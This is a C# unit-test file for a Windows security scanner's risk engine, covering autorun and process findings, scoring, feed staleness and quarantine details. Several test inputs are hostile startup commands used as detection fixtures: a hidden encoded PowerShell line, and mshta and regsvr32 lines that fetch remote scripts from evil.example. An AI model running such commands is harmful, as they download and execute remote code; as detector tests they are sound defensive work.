using Nirapotta.Core.Autoruns;
using Nirapotta.Core.Checks;
using Nirapotta.Core.Rules;

namespace Nirapotta.Core.Tests;

public class RiskEngineTests
{
    private static readonly RuleSet Rules = RuleSet.LoadEmbedded();
    private readonly RiskEngine _engine = new(Rules);

    private static AutorunEntry Entry(AutorunLocation loc, string command, bool exists = true)
    {
        var p = CommandLine.Parse(command);
        return new AutorunEntry(loc, "test", command, p.Image, p.Arguments, exists, p.UnquotedSpace);
    }

    [Fact]
    public void TheScanSaysWhetherItHadTheThreatListAndHowOldItIs()
    {
        var made = new DateTimeOffset(2026, 9, 1, 2, 17, 0, TimeSpan.Zero);
        var feed = new Nirapotta.Core.Feed.ThreatFeed(7, made, made.AddDays(7), new HashSet<string>(), new HashSet<string>());
        var clean = _engine.Assess([], []);

        Assert.False(clean.FeedChecked);                                   // straight from the engine: nothing known
        Assert.False(clean.WithFeed(null, made).FeedChecked);              // no list (feed off or not downloaded yet)
        Assert.True(clean.WithFeed(feed, made.AddDays(6)).FeedChecked);
        Assert.Null(clean.WithFeed(feed, made.AddDays(6)).StaleFeedMade);  // current
        Assert.Equal(made, clean.WithFeed(feed, made.AddDays(8)).StaleFeedMade);
        Assert.Equal(clean.Score, clean.WithFeed(feed, made.AddDays(8)).Score);
    }

    [Fact]
    public void EmbeddedRulesLoad()
    {
        Assert.Equal("windows", Rules.Platform);
        Assert.True(Rules.Rules.Count >= 20);
    }

    [Fact]
    public void CleanComputerScores100()
    {
        var a = _engine.Assess(
            [CheckResult.Of("firewall", CheckStatus.Pass), CheckResult.Of("defender", CheckStatus.Pass)],
            [Entry(AutorunLocation.RunKey, @"""C:\Program Files\Microsoft OneDrive\OneDrive.exe"" /background")]);
        Assert.Equal(100, a.Score);
        Assert.Empty(a.Findings);
    }

    [Theory]
    [InlineData(@"C:\Users\rina\AppData\Local\Temp\upd.exe", "WIN-001")]
    [InlineData(@"""C:\Users\rina\Downloads\scholarship_form.exe""", "WIN-001")]
    [InlineData(@"powershell.exe -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0AA==", "WIN-003")]
    [InlineData(@"C:\Windows\System32\mshta.exe https://evil.example/a.hta", "WIN-004")]
    [InlineData(@"regsvr32.exe /s /u /i:https://evil.example/x.sct scrobj.dll", "WIN-004")]
    [InlineData(@"wscript.exe C:\Users\rina\AppData\Roaming\run.vbs", "WIN-005")]
    public void SuspiciousStartupEntries(string command, string rule)
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, command)]);
        Assert.Equal(rule, Assert.Single(a.Findings).RuleId);
    }

    [Fact]
    public void ServiceFromUserFolderIsHigh()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.Service, @"C:\Users\rina\AppData\Roaming\svc\host.exe")]);
        Assert.Equal("WIN-002", Assert.Single(a.Findings).RuleId);
        Assert.Equal(Rules.Scoring.CapWhenHigh, a.Score);
    }

    [Fact]
    public void UserAppInAppDataRunKeyIsNotFlagged()
    {
        // Teams, Discord, Zoom and friends install per-user into AppData and start from Run: normal.
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, @"C:\Users\rina\AppData\Local\Discord\Update.exe --processStart Discord.exe")]);
        Assert.Empty(a.Findings);
    }

    [Fact]
    public void MissingImageIsLow()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.RunKey, @"""C:\Program Files\Old\old.exe""", exists: false)]);
        Assert.Equal("WIN-006", Assert.Single(a.Findings).RuleId);
        Assert.Equal(97, a.Score);
    }

    [Fact]
    public void UnquotedServicePathIsMedium()
    {
        var a = _engine.Assess([], [Entry(AutorunLocation.Service, @"C:\Program Files\Vendor App\svc.exe -k")]);
        Assert.Equal("WIN-007", Assert.Single(a.Findings).RuleId);
    }

    [Fact]
    public void ChecksMapToRules()
    {
        var a = _engine.Assess(
            [CheckResult.Of("antivirus", CheckStatus.Fail), CheckResult.Of("firewall", CheckStatus.Warning), CheckResult.Of("uac", CheckStatus.Pass)],
            []);
        Assert.Equal(["WIN-101", "WIN-105"], a.Findings.Select(f => f.RuleId));
        Assert.Equal(Rules.Scoring.CapWhenCritical, a.Score);
        Assert.Equal("antivirus", a.Findings[0].CheckId);
    }

    [Fact]
    public void RepeatedFindingsAreCappedPerRule()
    {
        var entries = Enumerable.Range(0, 10).Select(i => Entry(AutorunLocation.RunKey, $@"""C:\Program Files\Gone{i}\a.exe""", exists: false)).ToList();
        var a = _engine.Assess([], entries);
        Assert.Equal(10, a.Findings.Count);
        Assert.Equal(91, a.Score); // 100 − 3 × low(3)
    }

    private static AutorunEntry Proc(string path, SignatureStatus sig, bool knownBad = false) =>
        new(AutorunLocation.Process, Path.GetFileName(path.Replace('\\', '/')), path, path, "", true, false, sig, null, "ab".PadRight(64, 'c'), knownBad);

    [Theory]
    [InlineData(@"C:\Users\rina\Downloads\invoice.exe", SignatureStatus.NotSigned, "WIN-008")]
    [InlineData(@"C:\Users\rina\AppData\Local\Temp\x.exe", SignatureStatus.Untrusted, "WIN-008")]
    [InlineData(@"C:\Users\rina\AppData\Roaming\tool\t.exe", SignatureStatus.NotSigned, "WIN-009")]
    [InlineData(@"C:\Program Files\Vendor\app.exe", SignatureStatus.Invalid, "WIN-010")]
    public void RunningProcesses(string path, SignatureStatus sig, string rule) =>
        Assert.Equal(rule, Assert.Single(_engine.Assess([], [Proc(path, sig)]).Findings).RuleId);

    [Fact]
    public void SignedProgramsInUserFoldersAreFine() =>
        Assert.Empty(_engine.Assess([], [Proc(@"C:\Users\rina\AppData\Local\Discord\Discord.exe", SignatureStatus.Valid)]).Findings);

    [Fact]
    public void KnownMalwareIsCriticalEvenWhenSigned()
    {
        var a = _engine.Assess([], [Proc(@"C:\Program Files\Vendor\app.exe", SignatureStatus.Valid, knownBad: true)]);
        Assert.Equal("WIN-011", Assert.Single(a.Findings).RuleId);
        Assert.Equal(Rules.Scoring.CapWhenCritical, a.Score);
    }

    [Fact]
    public void ProcessesAreCountedSeparately()
    {
        var a = _engine.Assess([], [Proc(@"C:\Program Files\A\a.exe", SignatureStatus.Valid), Entry(AutorunLocation.RunKey, @"""C:\Program Files\B\b.exe""")]);
        Assert.Equal(1, a.ProcessCount);
        Assert.Equal(1, a.AutorunCount);
    }

    [Fact]
    public void AFullScanAnswerFitsThePipeWithRoomToSpare()
    {
        // Worst case: every finding uses the longest rule texts and the longest command.
        var longest = _engine.Assess([], [
            Proc(@"C:\Users\rina\Downloads\" + new string('x', 2000) + ".exe", SignatureStatus.NotSigned, knownBad: true),
        ]).Findings.Single();
        var entries = Enumerable.Range(0, 200).Select(i =>
            Proc($@"C:\Users\rina\Downloads\{i}" + new string('x', 2000) + ".exe", SignatureStatus.NotSigned, knownBad: true)).ToList();
        var a = _engine.Assess([], entries);
        Assert.Equal(RiskEngine.MaxFindings, a.Findings.Count);
        Assert.True(longest.Detail!.Length < RiskEngine.MaxDetailChars + 100);
        var checks = Enumerable.Range(0, 8).Select(i => new Checks.CheckResult($"check-{i}", Checks.CheckStatus.Warning,
            new Dictionary<string, string> { ["a"] = new string('y', 200), ["b"] = new string('z', 200) })).ToList();
        var bytes = System.Text.Json.JsonSerializer.SerializeToUtf8Bytes(
            new Ipc.PipeResponse(true, Checks: checks, Assessment: a), Ipc.IpcJson.Wire.PipeResponse);
        Assert.True(bytes.Length < Ipc.PipeProtocol.MaxMessageBytes / 2, $"{bytes.Length} bytes");
    }

    [Fact]
    public void AFindingCarriesItsProgramFileForQuarantine()
    {
        var f = _engine.Assess([], [Proc(@"C:\Users\rina\Downloads\invoice.exe", SignatureStatus.NotSigned)]).Findings.Single();
        Assert.Equal(@"C:\Users\rina\Downloads\invoice.exe", f.Path);
        Assert.Equal("ab".PadRight(64, 'c'), f.Sha256);

        var (alerts, _) = Notifications.FindingAlerts.Diff(new Assessment(0, [f], 0, 1), []);
        var facts = Assert.Single(alerts).Facts;
        Assert.Equal(f.Path, facts["path"]);
        Assert.Equal(f.Sha256, facts["sha256"]);
    }

    [Fact]
    public void AMissingOrUnhashedFileOrAnOverlongPathGetsNoQuarantine()
    {
        var missing = new AutorunEntry(AutorunLocation.RunKey, "gone", @"C:\Users\rina\Downloads\gone.exe", @"C:\Users\rina\Downloads\gone.exe", "", false, false);
        var unhashed = Proc(@"C:\Users\rina\Downloads\big.exe", SignatureStatus.NotSigned) with { Sha256 = null };
        var overlong = Proc(@"C:\Users\rina\Downloads\" + new string('x', RiskEngine.MaxPathChars) + ".exe", SignatureStatus.NotSigned);
        Assert.All(_engine.Assess([], [missing, unhashed, overlong]).Findings, f => Assert.Null(f.Path));
    }

    [Fact]
    public void TheLongestPathThatKeepsQuarantineStillFitsThePipe()
    {
        var prefix = @"C:\Users\rina\Downloads\";
        var entries = Enumerable.Range(0, 200).Select(i =>
        {
            var name = $"{i}.exe";
            return Proc(prefix + new string('x', RiskEngine.MaxPathChars - prefix.Length - name.Length) + name, SignatureStatus.NotSigned, knownBad: true);
        }).ToList();
        var a = _engine.Assess([], entries);
        Assert.All(a.Findings, f => Assert.Equal(RiskEngine.MaxPathChars, f.Path!.Length));
        var checks = Enumerable.Range(0, 8).Select(i => new Checks.CheckResult($"check-{i}", Checks.CheckStatus.Warning,
            new Dictionary<string, string> { ["a"] = new string('y', 200), ["b"] = new string('z', 200) })).ToList();
        var bytes = System.Text.Json.JsonSerializer.SerializeToUtf8Bytes(
            new Ipc.PipeResponse(true, Checks: checks, Assessment: a), Ipc.IpcJson.Wire.PipeResponse);
        Assert.True(bytes.Length < Ipc.PipeProtocol.MaxMessageBytes / 2, $"{bytes.Length} bytes");
    }
}
